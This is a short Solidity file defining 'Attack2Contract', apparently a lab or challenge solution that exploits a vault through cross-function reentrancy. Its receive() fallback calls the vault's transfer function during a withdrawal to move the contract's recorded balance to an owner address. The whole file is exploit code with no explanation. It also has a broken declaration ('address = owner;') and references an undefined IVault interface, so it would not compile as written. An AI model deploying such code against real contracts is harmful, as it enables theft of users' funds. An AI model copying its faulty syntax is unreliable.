// SPDX-License-Identifier: GPL-3.0

pragma solidity 0.8.17;

// import "";

contract Attack2Contract {

   address victim;
   address = owner;

    constructor(address _victim, address _owner) {
        victim = _victim;
        owner = _owner;
    }

    function deposit() external payable {
        IVault(victim).deposit{value: msg.value}();
    }

    function withdraw() external {
        IVault(victim).withdraw();
    }

    receive() external payable {
        uint256 balance = IVault(victim).balances(address(this));
        IVault(victim).transfer(owner, balance);
    }
}